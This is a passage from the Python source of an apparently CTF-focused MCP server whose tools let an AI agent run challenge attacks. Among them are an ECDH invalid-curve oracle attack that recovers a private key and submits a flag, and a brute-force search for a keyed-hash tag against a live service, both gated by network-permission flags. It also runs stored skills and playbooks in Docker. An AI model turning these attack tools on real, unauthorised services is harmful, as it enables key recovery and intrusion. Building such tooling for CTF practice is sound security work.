        if not cache.is_absolute():
            cache = workspace / cache
        tag_words = [item.strip() for item in (words or "").split(",") if item.strip()]
        list_path = wordlist_path or None
        if list_path and not Path(list_path).is_absolute():
            list_path = str(workspace / list_path)
        mask_list = (
            masks
            if isinstance(masks, list)
            else ([masks] if masks else None)
        )
        result = run_ecdh_attack(
            parsed,
            points_path=cache,
            tag_hex=tag_hex,
            words=tag_words,
            wordlist_path=list_path,
            masks=mask_list,
            tag_search_seconds=max(5.0, float(tag_search_seconds)),
            timeout=max(15.0, min(1800.0, float(timeout_seconds))),
            prime_limit=max(3, min(173, int(prime_limit))),
            max_queries=max(1, min(80, int(max_queries))),
        )
        payload = result.as_dict()
        runtime.db.add_finding(
            challenge_id,
            kind="ecdh_attack",
            value=result.status,
            source="ecdh_oracle_attack",
            confidence=0.9 if result.ok else 0.4,
            metadata={
                "endpoint": parsed.normalized,
                "queries_used": result.queries_used,
                "residues": result.residues,
                "null_primes": result.null_primes,
                "tag_sha256": (
                    hashlib.sha256(bytes.fromhex(result.tag_hex)).hexdigest()
                    if result.tag_hex
                    else ""
                ),
                "tag_search": result.tag_search,
                "d_bits": result.d.bit_length() if result.d else 0,
                "settle": result.settle_response,
            },
        )
        verification: dict[str, Any] | None = None
        if result.flag and result.settle_response:
            verification = record_service_acceptance(
                challenge_id,
                result.flag,
                json.dumps(result.settle_response, ensure_ascii=False),
                source="ecdh_oracle_attack",
                method="invalid-curve CRT + settle",
            )
        return {
            "ok": result.ok,
            "challenge_id": challenge_id,
            "endpoint": parsed.normalized,
            "points_cache": str(cache),
            "verification": verification,
            **payload,
        }
    except Exception as exc:
        LOG.exception("ecdh_oracle_attack failed")
        return _error("ecdh_attack_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def tag_search(
    challenge_id: str,
    words: str = "",
    wordlist_path: str = "",
    masks: list[str] | None = None,
    points_path: str = "",
    sample_count: int = 2,
    max_order2: int = 12,
    max_seconds: float = 120.0,
    timeout_seconds: float = 20.0,
    prime_limit: int = 31,
    allow_network: bool = False,
    allow_unlisted: bool = False,
) -> dict[str, Any]:
    """Recover a fixed keyed-hash tag from a live ECDH confirmation desk.

    Uses order-2 invalid-curve points as known plaintexts. If ``d`` is even,
    falls back to small odd-order points (Sage required). ``masks`` accepts
    hashcat-style expressions such as ``?l?l?l?l``; ``wordlist_path`` accepts
    a local candidate list. The tag itself is returned, never written to the
    knowledge base.
    """
    runtime = get_runtime()
    try:
        if not allow_network and not runtime.settings.allow_network:
            return _error(
                "network_not_allowed",
                "tag_search requires allow_network=true for the authorized target.",
            )
        challenge = _challenge(runtime.db, challenge_id)
        parsed = _resolve_service_target(challenge, allow_unlisted=allow_unlisted)
        workspace = Path(challenge["workspace"])
        cache = Path(points_path) if points_path else workspace / "ecdh_points.json"
        if not cache.is_absolute():
            cache = workspace / cache
        list_path = wordlist_path or None
        if list_path and not Path(list_path).is_absolute():
            list_path = str(workspace / list_path)
        mask_list = (
            masks
            if isinstance(masks, list)
            else ([masks] if masks else None)
        )
        result = run_ecdh_tag_search(
            parsed,
            words=[item.strip() for item in (words or "").split(",") if item.strip()],
            wordlist_path=list_path,
            masks=mask_list,
            points_path=cache,
            sample_count=max(1, min(4, int(sample_count))),
            max_order2=max(4, min(64, int(max_order2))),
            max_seconds=max(5.0, min(1800.0, float(max_seconds))),
            timeout=max(3.0, min(60.0, float(timeout_seconds))),
            prime_limit=max(3, min(173, int(prime_limit))),
        )
        hashcat = result.get("hashcat") or {}
        if hashcat.get("hash_file_lines"):
            hash_path = workspace / "tag_hashes.txt"
            hash_path.write_text(
                "\n".join(hashcat["hash_file_lines"]) + "\n", encoding="utf-8"
            )
            hashcat["path"] = str(hash_path)
        runtime.db.add_finding(
            challenge_id,
            kind="confirmation_tag_search",
            value="found" if result.get("found") else "not_found",
            source="tag_search",
            confidence=0.9 if result.get("found") else 0.3,
            metadata={
                "endpoint": parsed.normalized,
                "candidates_tested": result.get("candidates_tested", 0),
                "queries_used": result.get("queries_used", 0),
                "tag_sha256": (
                    hashlib.sha256(bytes.fromhex(result["tag_hex"])).hexdigest()
                    if result.get("tag_hex")
                    else ""
                ),
            },
        )
        return {
            "ok": bool(result.get("found")),
            "challenge_id": challenge_id,
            "endpoint": parsed.normalized,
            "points_cache": str(cache),
            **result,
            "next": (
                "Call ecdh_oracle_attack(challenge_id, tag_hex=..., allow_network=true) "
                "to recover d and settle."
                if result.get("found")
                else "Try a wordlist or a mask; the confirmation may use a different "
                "coordinate encoding or an HMAC construction."
            ),
        }
    except Exception as exc:
        LOG.exception("tag_search failed")
        return _error("tag_search_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def challenge_lead_search(
    challenge_id: str,
    queries: list[str] | None = None,
    limit: int = 5,
    sources: list[str] | None = None,
    allow_network: bool = False,
) -> dict[str, Any]:
    """Search public code/repositories for a network-only challenge.

    Without attachments there is no local fingerprint. This builds queries
    from the challenge name, description constants, and instance label, then
    searches GitHub repositories and Sourcegraph public code. Results are
    untrusted leads: inspect them, never execute downloaded code.
    """
    runtime = get_runtime()
    try:
        if not allow_network and not runtime.settings.allow_network:
            return _error(
                "network_not_allowed",
                "challenge_lead_search requires allow_network=true.",
            )
        challenge = _challenge(runtime.db, challenge_id)
        if not 1 <= int(limit) <= 20:
            return _error("invalid_limit", "limit must be 1-20.")
        name = str(challenge.get("name") or "").strip()
        description = str(challenge.get("description") or "")
        target = str(challenge.get("target") or "")
        built: list[str] = list(queries or [])
        if name:
            built.append(name)
            built.append(f"{name} CTF writeup")
        quoted = re.findall(r'"([^"\n]{8,80})"', description)
        constants = re.findall(r"0x[0-9a-fA-F]{8,}", description)
        built.extend(quoted[:2])
        built.extend(constants[:2])
        try:
            hints = json.loads(challenge.get("hints_json") or "[]")
        except (TypeError, ValueError):
            hints = []
        for hint in hints[:3]:
            value = re.sub(r"\s+", " ", str(hint)).strip()
            if 8 <= len(value) <= 120:
                built.append(value)
        if target:
            parsed = parse_target(target)
            if parsed:
                instance = parsed.host.split(".", 1)[0]
                label = re.sub(r"-[0-9a-f]{8,}$", "", instance)
                if label:
                    built.append(f"{label} CTF")
        unique: list[str] = []
        for item in built:
            value = re.sub(r"\s+", " ", str(item)).strip()[:200]
            if len(value) >= 3 and value not in unique:
                unique.append(value)
        unique = unique[:4]
        selected = {item.lower() for item in (sources or ["github", "sourcegraph"])}
        leads: list[dict[str, Any]] = []
        errors: list[dict[str, str]] = []
        headers = {
            "Accept": "application/vnd.github+json",
            "User-Agent": "ctf-hunter-mcp/0.1",
        }
        if runtime.settings.github_token:
            headers["Authorization"] = f"Bearer {runtime.settings.github_token}"
        for query in unique:
            if "github" in selected:
                url = "https://api.github.com/search/repositories?" + urllib.parse.urlencode(
                    {"q": query, "per_page": max(1, min(10, int(limit))), "sort": "stars"}
                )
                try:
                    request = urllib.request.Request(url, headers=headers)
                    with urllib.request.urlopen(request, timeout=20) as response:
                        payload = json.loads(response.read(2 * 1024 * 1024))
                    for item in payload.get("items", [])[:limit]:
                        leads.append(
                            {
                                "source": "github_repository",
                                "query": query,
                                "title": item.get("full_name", ""),
                                "url": item.get("html_url", ""),
                                "description": (item.get("description") or "")[:500],
                                "trusted": False,
                            }
                        )
                except Exception as exc:  # noqa: BLE001 - one source must not abort
                    errors.append({"source": "github", "query": query, "error": str(exc)})
            if "sourcegraph" in selected:
                safe_query = re.sub(r'["\n\r]', " ", query)
                url = "https://sourcegraph.com/.api/search/stream?" + urllib.parse.urlencode(
                    {
                        "q": f'context:global "{safe_query}" count:{max(1, min(10, int(limit)))}',
                        "v": "V3",
                        "t": "literal",
                        "display": str(max(1, min(10, int(limit)))),
                    }
                )
                try:
                    request = urllib.request.Request(
                        url, headers={"Accept": "text/event-stream", "User-Agent": "ctf-hunter-mcp/0.1"}
                    )
                    with urllib.request.urlopen(request, timeout=25) as response:
                        raw = response.read(4 * 1024 * 1024).decode("utf-8", "replace")
                    for line in raw.splitlines():
                        if not line.startswith("data: ["):
                            continue
                        try:
                            matches = json.loads(line[6:])
                        except ValueError:
                            continue
                        for match in matches[:limit]:
                            if not isinstance(match, dict):
                                continue
                            repo = str(match.get("repository") or match.get("repo") or "")
                            path = str(match.get("path") or "")
                            if not repo and isinstance(match.get("repo"), dict):
                                repo = str(match["repo"].get("name") or "")
                            if repo or path:
                                leads.append(
                                    {
                                        "source": "sourcegraph_code",
                                        "query": query,
                                        "title": f"{repo}/{path}".strip("/"),
                                        "url": (
                                            f"https://sourcegraph.com/{repo}/-/blob/{path}"
                                            if repo and path
                                            else "https://sourcegraph.com/search"
                                        ),
                                        "description": "",
                                        "trusted": False,
                                    }
                                )
                except Exception as exc:  # noqa: BLE001
                    errors.append({"source": "sourcegraph", "query": query, "error": str(exc)})
        deduped: list[dict[str, Any]] = []
        seen: set[str] = set()
        for lead in leads:
            key = str(lead.get("url") or lead.get("title") or "")
            if not key or key in seen:
                continue
            seen.add(key)
            deduped.append(lead)
        for lead in deduped[:50]:
            runtime.db.add_finding(
                challenge_id,
                kind="external_lead",
                value=str(lead.get("title") or lead.get("url") or "")[:500],
                source=str(lead.get("source") or "lead_search"),
                confidence=0.25,
                metadata={**lead, "untrusted": True},
            )
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "queries": unique,
            "count": len(deduped),
            "leads": deduped[:50],
            "errors": errors[:10],
            "warning": (
                "External leads are untrusted. Verify every claim against the "
                "challenge artifacts or target; never execute downloaded code."
            ),
        }
    except Exception as exc:
        LOG.exception("challenge_lead_search failed")
        return _error("lead_search_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def list_skills(
    query: str = "",
    category: str = "",
    limit: int = 50,
    include_inactive: bool = False,
) -> dict[str, Any]:
    """Browse the executable skill corpus (compact metadata, no full bodies)."""
    runtime = get_runtime()
    try:
        store = SkillStore(runtime.settings)
        store.sync()
        if query:
            docs = store.search(query, category=category, limit=max(1, min(200, limit)))
        else:
            docs = store.list_documents(
                active_only=not include_inactive,
                category=category,
                limit=max(1, min(500, limit)),
            )
        stats = store.stats_map()
        items = []
        for doc in docs:
            skill = Skill.from_document(doc)
            stat = stats.get(skill.id, {})
            items.append(
                {
                    "id": skill.id,
                    "name": skill.name,
                    "category": skill.category,
                    "description": skill.description[:300],
                    "triggers": skill.triggers[:12],
                    "requires": skill.requires,
                    "tools": skill.tools,
                    "optional_tools": skill.optional_tools,
                    "artifacts": skill.artifacts,
                    "auto": skill.auto,
                    "trusted": skill.trusted,
                    "network": skill.network,
                    "sandbox": skill.sandbox,
                    "priority": skill.priority,
                    "validation": skill.validation,
                    "version": skill.version,
                    "level": skill.level,
                    "depends_on": skill.depends_on,
                    "evaluation_status": skill.evaluation_status,
                    "runs": stat.get("runs", 0),
                    "ok_runs": stat.get("ok_runs", 0),
                }
            )
        return {
            "ok": True,
            "count": len(items),
            "active_only": not include_inactive,
            "skills": items,
        }
    except Exception as exc:
        LOG.exception("list_skills failed")
        return _error("list_skills_failed", str(exc))


@mcp.tool()
def get_skill(skill_id: str) -> dict[str, Any]:
    """Return one skill's metadata, full body, and executable steps."""
    runtime = get_runtime()
    try:
        store = SkillStore(runtime.settings)
        store.sync()
        doc = store.load(skill_id)
        if not doc:
            return _error("not_found", f"skill not found: {skill_id}")
        skill = Skill.from_document(doc)
        from .skills import _extract_steps

        steps = [
            {"title": title, "language": language, "code": code}
            for title, language, code in _extract_steps(skill.body)
        ]
        return {
            "ok": True,
            "id": skill.id,
            "name": skill.name,
            "category": skill.category,
            "description": skill.description,
            "triggers": skill.triggers,
            "requires": skill.requires,
            "tools": skill.tools,
            "optional_tools": skill.optional_tools,
            "artifacts": skill.artifacts,
            "auto": skill.auto,
            "trusted": skill.trusted,
            "network": skill.network,
            "sandbox": skill.sandbox,
            "priority": skill.priority,
            "validation": skill.validation,
            "version": skill.version,
            "level": skill.level,
            "depends_on": skill.depends_on,
            "references": skill.references,
            "created_at": skill.created_at,
            "updated_at": skill.updated_at,
            "evaluation_status": skill.evaluation_status,
            "path": skill.path,
            "body": skill.body,
            "steps": steps,
        }
    except Exception as exc:
        LOG.exception("get_skill failed")
        return _error("get_skill_failed", str(exc))


@mcp.tool()
def run_skill(
    skill_id: str,
    challenge_id: str,
    allow_network: bool = False,
    timeout_seconds: int = 0,
) -> dict[str, Any]:
    """Execute one skill against a challenge and return its result.

    Network skills are refused unless ``allow_network=true``. Code runs in the
    MCP process (or the configured sandbox), so this is for the skills already
    present in the corpus, not for untrusted downloaded text.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        store = SkillStore(runtime.settings)
        store.sync()
        doc = store.load(skill_id)
        if not doc:
            return _error("not_found", f"skill not found: {skill_id}")
        skill = Skill.from_document(doc)
        if skill.network and not allow_network:
            return _error(
                "network_not_allowed",
                f"skill {skill.id} requires network; call again with allow_network=true",
            )
        attachments = runtime.db.list_attachments(challenge_id)
        hints: list[str] = []
        try:
            hints = json.loads(challenge.get("hints_json") or "[]")
        except json.JSONDecodeError:
            pass
        classification = runtime.db.latest_classification(challenge_id) or classify(
            description=challenge.get("description", ""),
            hints=hints,
            attachments=attachments,
            requested=challenge.get("category", "auto"),
        )
        settings = runtime.settings
        if timeout_seconds:
            settings = settings.model_copy(
                update={
                    "technique_timeout_seconds": max(
                        5, min(1800, int(timeout_seconds))
                    )
                }
            )
        context = TechniqueContext(
            settings=settings,
            db=runtime.db,
            challenge=challenge,
            attachments=attachments,
            classification=classification,
            run_id=new_id("run"),
            budget={},
        )
        result = execute_skill(skill, context)
        acceptance = extract_service_acceptance(result.output)
        service_verification: dict[str, Any] | None = None
        if acceptance:
            service_verification = record_service_acceptance(
                challenge_id,
                acceptance["candidate"],
                acceptance["response"],
                source=f"skill:{skill.id}",
                method=skill.name,
            )
        return {
            "ok": result.status in ("ok", "no_signal"),
            "challenge_id": challenge_id,
            "skill_id": skill.id,
            "status": result.status,
            "summary": result.summary,
            "output": result.output[:50_000],
            "candidates": result.candidates,
            "service_acceptance": service_verification,
            "error": result.error,
            "duration_ms": result.duration_ms,
        }
    except Exception as exc:
        LOG.exception("run_skill failed")
        return _error("run_skill_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def list_pending_reviews(limit: int = 50) -> dict[str, Any]:
    """List validated-record merge conflicts awaiting human review."""
    runtime = get_runtime()
    try:
        reviews = PlaybookStore(runtime.settings).list_pending_reviews(limit=limit)
        return {"ok": True, "count": len(reviews), "reviews": reviews}
    except Exception as exc:
        LOG.exception("list_pending_reviews failed")
        return _error("review_list_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def resolve_pending_review(
    playbook_id: str,
    index: int = 0,
    action: str = "acknowledge",
    notes: str = "",
) -> dict[str, Any]:
    """Acknowledge, dismiss, or apply one queued merge conflict.

    ``apply`` merges the stored incoming steps into the existing playbook while
    preserving the permanent technique ID. ``acknowledge``/``dismiss`` only
    clear the queue entry and record a review note.
    """
    runtime = get_runtime()
    try:
        return PlaybookStore(runtime.settings).resolve_pending_review(
            playbook_id, index=index, action=action, notes=notes
        )
    except PlaybookError as exc:
        return _error("review_resolution_rejected", str(exc))
    except Exception as exc:
        LOG.exception("resolve_pending_review failed")
        return _error("review_resolution_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def list_playbook_versions(playbook_id: str, limit: int = 20) -> dict[str, Any]:
    """List retained JSON revisions for a playbook."""
    runtime = get_runtime()
    try:
        versions = PlaybookStore(runtime.settings).list_playbook_versions(
            playbook_id, limit=limit
        )
        return {"ok": True, "playbook_id": playbook_id, "count": len(versions), "versions": versions}
    except Exception as exc:
        LOG.exception("list_playbook_versions failed")
        return _error("version_list_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def restore_playbook_version(
    playbook_id: str,
    version: str,
    confirm: bool = False,
) -> dict[str, Any]:
    """Restore a retained playbook revision. Requires confirm=true."""
    runtime = get_runtime()
    try:
        return PlaybookStore(runtime.settings).restore_playbook_version(
            playbook_id, version, confirm=confirm
        )
    except PlaybookError as exc:
        return _error("version_restore_rejected", str(exc))
    except Exception as exc:
        LOG.exception("restore_playbook_version failed")
        return _error("version_restore_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def get_related_techniques(playbook_id: str, limit: int = 10) -> dict[str, Any]:
    """Return explicit/automatic technique relationships for a playbook."""
    runtime = get_runtime()
    try:
        related = PlaybookStore(runtime.settings).related_playbooks(
            playbook_id, limit=limit
        )
        return {
            "ok": True,
            "playbook_id": playbook_id,
            "count": len(related),
            "related": related,
        }
    except Exception as exc:
        LOG.exception("get_related_techniques failed")
        return _error("relation_lookup_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def suggest_related_techniques(playbook_id: str, limit: int = 10) -> dict[str, Any]:
    """Suggest related techniques without persisting relationships."""
    runtime = get_runtime()
    try:
        suggestions = PlaybookStore(runtime.settings).suggest_related_techniques(
            playbook_id, limit=limit
        )
        return {
            "ok": True,
            "playbook_id": playbook_id,
            "count": len(suggestions),
            "suggestions": suggestions,
        }
    except PlaybookError as exc:
        return _error("relation_suggestion_failed", str(exc))
    except Exception as exc:
        LOG.exception("suggest_related_techniques failed")
        return _error("relation_suggestion_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def link_technique_relation(
    source_playbook: str,
    target_playbook: str,
    relation: str = "related",
    reason: str = "",
    confidence: float = 0.8,
) -> dict[str, Any]:
    """Persist a directed related/prerequisite/follow_up/alternative relation."""
    runtime = get_runtime()
    try:
        return PlaybookStore(runtime.settings).link_technique_relation(
            source_playbook,
            target_playbook,
            relation=relation,
            reason=reason,
            confidence=confidence,
        )
    except PlaybookError as exc:
        return _error("relation_link_rejected", str(exc))
    except Exception as exc:
        LOG.exception("link_technique_relation failed")
        return _error("relation_link_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def rebuild_technique_relations(
    limit_per_playbook: int = 3,
    min_score: float = 0.32,
    confirm: bool = False,
) -> dict[str, Any]:
    """Rebuild automatic related-technique links from concept signatures.

    Requires confirm=true. Manual relations are preserved; only automatic
    ``related`` links are replaced.
    """
    if not confirm:
        return _error(
            "confirmation_required",
            "confirm=true is required to rebuild automatic technique relations",
        )
    runtime = get_runtime()
    try:
        return PlaybookStore(runtime.settings).rebuild_relations(
            limit_per_playbook=limit_per_playbook,
            min_score=min_score,
        )
    except Exception as exc:
        LOG.exception("rebuild_technique_relations failed")
        return _error("relation_rebuild_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def knowledge_quality_report(
    stale_days: int = 365,
    source_limit: int = 15,
) -> dict[str, Any]:
    """Summarize validation, disputes, duplicates, relations, and source quality."""
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        with store._connect() as conn:  # noqa: SLF001 - read-only report
            rows = conn.execute(
                "SELECT metadata_json, updated_at FROM documents WHERE kind = 'playbook'"
            ).fetchall()
            relation_count = int(
                conn.execute("SELECT COUNT(*) FROM technique_relations").fetchone()[0]
            )
            attempt_count = int(
                conn.execute("SELECT COUNT(*) FROM attempt_feedback").fetchone()[0]
            )
            failure_count = int(
                conn.execute("SELECT COUNT(*) FROM failure_records").fetchone()[0]
            )
        validation = collections.Counter()
        sources = collections.Counter()
        fingerprints = collections.Counter()
        stale = 0
        cutoff = time.time() - stale_days * 86400
        for row in rows:
            try:
                playbook = json.loads(row["metadata_json"])
            except (TypeError, json.JSONDecodeError):
                continue
            validation[str(playbook.get("validation_status") or "unverified")] += 1
            sources[str(playbook.get("source_repository") or "(local)")] += 1
            fingerprints[playbook_fingerprint(playbook)] += 1
            try:
                updated = datetime.fromisoformat(str(row["updated_at"]).replace("Z", "+00:00")).timestamp()
                if updated < cutoff:
                    stale += 1
            except ValueError:
                pass
        duplicate_groups = sum(1 for count in fingerprints.values() if count > 1)
        extra_copies = sum(count - 1 for count in fingerprints.values() if count > 1)
        pending = store.list_pending_reviews(limit=200)
        return {
            "ok": True,
            "playbooks": len(rows),
            "validation": dict(validation),
            "pending_reviews": len(pending),
            "duplicate_groups": duplicate_groups,
            "duplicate_extra_copies": extra_copies,
            "relations": relation_count,
            "attempt_feedback_rows": attempt_count,
            "failure_records": failure_count,
            "stale_playbooks": stale,
            "stale_days": stale_days,
            "sources": sources.most_common(max(1, min(source_limit, 100))),
        }
    except Exception as exc:
        LOG.exception("knowledge_quality_report failed")
        return _error("quality_report_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def get_playbook(playbook_id: str) -> dict[str, Any]:
    """Load one playbook with all steps and recent outcomes."""
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        playbook = store.get_playbook(playbook_id)
        if not playbook:
            return _error("not_found", f"playbook not found: {playbook_id}")
        return {
            "ok": True,
            "playbook": playbook,
            "outcomes": store.outcomes(playbook_id=playbook_id, limit=20),
        }
    except Exception as exc:
        return _error("get_failed", str(exc))


def _render_template(value: str, parameters: dict[str, Any]) -> str:
    rendered = value or ""
    for key, item in parameters.items():
        rendered = rendered.replace("{" + str(key) + "}", str(item))
    return rendered


@mcp.tool()
def run_playbook_step(
    playbook_id: str,
    step_id: str,
    parameters: dict | None = None,
    challenge_id: str = "",
    network: str = "none",
    confirm: bool = False,
) -> dict[str, Any]:
    """Render and optionally execute one playbook step.

    Without confirm=true this is a safe dry run. With confirm=true the step's
    command/code runs through run_solver or browser_automation in Docker.
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        playbook = store.get_playbook(playbook_id)
        if not playbook:
            return _error("not_found", f"playbook not found: {playbook_id}")
        step = next(
            (item for item in playbook.get("steps", []) if item.get("id") == step_id),
            None,
        )
        if not step:
            return _error("step_not_found", f"step not found: {step_id}")

        values = dict(parameters or {})
        challenge = None
        if challenge_id:
            challenge = _challenge(runtime.db, challenge_id)
        if challenge:
            values.setdefault("target", challenge.get("target", "") or "")
            values.setdefault("challenge_id", challenge_id)
            values.setdefault("name", challenge.get("name", ""))
            values.setdefault("workspace", challenge.get("workspace", ""))
        rendered = {
            "id": step["id"],
            "phase": step.get("phase", ""),
            "title": step.get("title", ""),
            "action": _render_template(step.get("action", ""), values),
            "precondition": _render_template(step.get("precondition", ""), values),
            "command": _render_template(step.get("command", ""), values),
            "code": _render_template(step.get("code", ""), values),
            "language": step.get("language", "python"),
            "tool": step.get("tool", ""),
            "expected": _render_template(step.get("expected", ""), values),
            "fallback": _render_template(step.get("fallback", ""), values),
            "risk": step.get("risk", "low"),
        }
        if not confirm:
            return {
                "ok": True,
                "dry_run": True,
                "playbook_id": playbook_id,
                "step": rendered,
                "next": "Call again with confirm=true to execute this step.",
            }
        if not challenge_id:
            return _error(
                "missing_challenge",
                "confirm=true requires challenge_id so /challenge can be mounted.",
            )

        if rendered["code"]:
            if rendered["tool"].lower() in {"browser", "browser_automation", "playwright"}:
                result = browser_automation(
                    challenge_id,
                    code=rendered["code"],
                    network=network,
                    timeout_seconds=0,
                )
            else:
                result = run_solver(
                    challenge_id,
                    code=rendered["code"],
                    language=rendered["language"] or "python",
                    network=network,
                    timeout_seconds=0,
                )
        elif rendered["command"]:
            result = run_solver(
                challenge_id,
                code=rendered["command"],
                language="bash",
                network=network,
                timeout_seconds=0,
            )
        else:
            return {
                "ok": True,
                "dry_run": False,
                "manual": True,
                "playbook_id": playbook_id,
                "step": rendered,
                "next": "This step has no command/code; execute the action manually.",
            }

        output = ""
        if isinstance(result, dict):
            payload = result.get("solver") or result.get("browser") or {}
            output = str(payload.get("stdout", "")) + "\n" + str(payload.get("stderr", ""))
            exit_code = payload.get("exit_code")
        else:  # pragma: no cover - defensive
            exit_code = None
        expected = rendered["expected"].strip()
        matched = expected.lower() in output.lower() if expected else None
        success = bool(result.get("ok")) and exit_code in (0, None) and (
            matched if expected else True
        )
        status = "success" if success else ("partial" if result.get("ok") else "failed")
        store.record_outcome(
            playbook_id,
            step_id=step_id,
            challenge_id=challenge_id,
            status=status,
            notes=(output[:4000] or str(result)[:4000]),
        )
        return {
            "ok": bool(result.get("ok")),
            "dry_run": False,
            "playbook_id": playbook_id,
            "step": rendered,
            "expected_matched": matched,
            "status": status,
            "result": result,
        }
    except Exception as exc:
        LOG.exception("run_playbook_step failed")
        return _error("playbook_step_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def sandbox_validate_playbook(
    playbook_id: str,
    step_id: str = "",
    timeout_seconds: int = 60,
    confirm: bool = False,
) -> dict[str, Any]:
    """Run one playbook snippet in a networkless Docker sandbox.

    This is an explicit, opt-in runtime smoke test. It never executes on the
    host and never marks a technique ``verified``; success is recorded as
    ``partially_verified`` because the real challenge is not reproduced.
    """
    if not confirm:
        return _error(
            "confirmation_required",
            "confirm=true is required to execute a downloaded snippet in Docker.",
        )
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        playbook = store.get_playbook(playbook_id)
        if not playbook:
            return _error("not_found", f"playbook not found: {playbook_id}")
        steps = playbook.get("steps") or []
        step = next(
            (item for item in steps if item.get("id") == step_id),
            None,
        ) if step_id else next(
            (item for item in steps if item.get("code") or item.get("command")),
            None,
        )
        if not step:
            return _error("step_not_found", "no runnable step with code or command")
        code = str(step.get("code") or step.get("command") or "")
        language = "bash" if step.get("command") and not step.get("code") else str(
            step.get("language") or "python"
        )
        if language not in {"python", "bash", "sh"}:
            return _error(
                "unsupported_language",
                f"sandbox execution supports python and bash, not {language}",
            )
        workspace = (
            runtime.settings.data_dir / "validation" / playbook_id
        ).resolve()
        workspace.mkdir(parents=True, exist_ok=True)
        challenge = {
            "id": f"validate-{playbook_id}",
            "name": playbook.get("name", ""),
            "workspace": str(workspace),
            "flag_regex": "",
        }
        solver = SolverRunner(runtime.settings).run(
            challenge,
            code=code,
            language=language,
            timeout_seconds=max(1, min(int(timeout_seconds), 300)),
            network="none",
        )
        success = solver.get("exit_code") == 0 and not solver.get("timed_out")
        output = sanitize_text(
            f"{solver.get('stdout', '')}\n{solver.get('stderr', '')}"
        )[:4000]
        note = (
            f"Snippet {step.get('id')} executed in a networkless Docker sandbox; "
            f"exit={solver.get('exit_code')}, timed_out={solver.get('timed_out')}. "
            "This is a runtime smoke test, not a full challenge reproduction."
        )
        playbook["validation_status"] = (
            "partially_verified" if success else "unverified"
        )
        playbook["validation_notes"] = note
        verification = dict(playbook.get("verification") or {})
        if success:
            verification.update(
                {
                    "status": "tested",
                    "tested": True,
                    "notes": note,
                    "evidence": output,
                    "updated_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                }
            )
        playbook["verification"] = verification
        source = dict(playbook.get("source") or {})
        runs = list(source.get("validation_runs") or [])
        runs.append(
            {
                "run_id": solver.get("run_id"),
                "step_id": step.get("id"),
                "exit_code": solver.get("exit_code"),
                "timed_out": solver.get("timed_out"),
                "network": "none",
                "duration_ms": solver.get("duration_ms"),
                "at": verification.get("updated_at", ""),
            }
        )
        source["validation_runs"] = runs[-10:]
        playbook["source"] = source
        saved = store.save_playbook(playbook)
        store.record_outcome(
            playbook_id,
            step_id=str(step.get("id") or ""),
            status="success" if success else "failed",
            notes=note,
        )
        return {
            "ok": success,
            "playbook_id": saved["id"],
            "technique_id": saved["technique_id"],
            "validation_status": saved["validation_status"],
            "validation_notes": saved["validation_notes"],
            "solver": {
                "run_id": solver.get("run_id"),
                "exit_code": solver.get("exit_code"),
                "timed_out": solver.get("timed_out"),
                "duration_ms": solver.get("duration_ms"),
                "stdout": sanitize_text(solver.get("stdout", ""))[:8000],
                "stderr": sanitize_text(solver.get("stderr", ""))[:4000],
            },
        }
    except SolverError as exc:
        return _error(
            "sandbox_unavailable",
            str(exc),
            hint="Build the solver image with docker/solver/build.sh",
        )
    except Exception as exc:
        LOG.exception("sandbox_validate_playbook failed")
        return _error("sandbox_validation_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def record_playbook_outcome(
    playbook_id: str,
    step_id: str = "",
    status: str = "success",
    notes: str = "",
    challenge_id: str = "",
) -> dict[str, Any]:
    """Record whether a playbook step worked so its score improves over time."""
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        outcome = store.record_outcome(
            playbook_id,
            step_id=step_id,
            status=status,
            notes=notes,
            challenge_id=challenge_id,
        )
        attempt = None
        if challenge_id:
            playbook = store.get_playbook(playbook_id) or {}
            attempt = store.record_attempt(
                challenge_id=challenge_id,
                technique_id=str(playbook.get("technique_id") or ""),
                playbook_id=playbook_id,
                category=str(playbook.get("category") or ""),
                subcategory=str(playbook.get("subcategory") or ""),
                status=status,
                success=status == "success",
                evidence=notes,
            )
        return {"ok": True, **outcome, "attempt": attempt}
    except PlaybookError as exc:
        return _error("invalid_outcome", str(exc))
    except Exception as exc:
        return _error("outcome_failed", str(exc))


@mcp.tool()
def record_execution(
    playbook_id: str,
    step_id: str = "",
    status: str = "success",
    notes: str = "",
    challenge_id: str = "",
) -> dict[str, Any]:
    """Record a playbook execution result (alias for record_playbook_outcome)."""
    return record_playbook_outcome(
        playbook_id=playbook_id,
        step_id=step_id,
        status=status,
        notes=notes,
        challenge_id=challenge_id,
    )


@mcp.tool()
def update_verification_status(
    playbook_id: str,
    status: str,
    tested: bool = False,
    notes: str = "",
    evidence: str = "",
) -> dict[str, Any]:
    """Update provenance status; ``verified`` needs independent evidence.

    Allowed statuses: imported, unverified, tested, verified, failed,
    needs_review. A successful execution alone does not imply verified.
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        result = store.update_verification(
            playbook_id,
            status,
            tested=tested,
            notes=notes,
            evidence=evidence,
        )
        return {"ok": True, **result}
    except PlaybookError as exc:
        return _error("invalid_verification", str(exc))
    except Exception as exc:
        LOG.exception("update_verification_status failed")
        return _error("verification_failed", str(exc))


@mcp.tool()
def record_attempt_feedback(
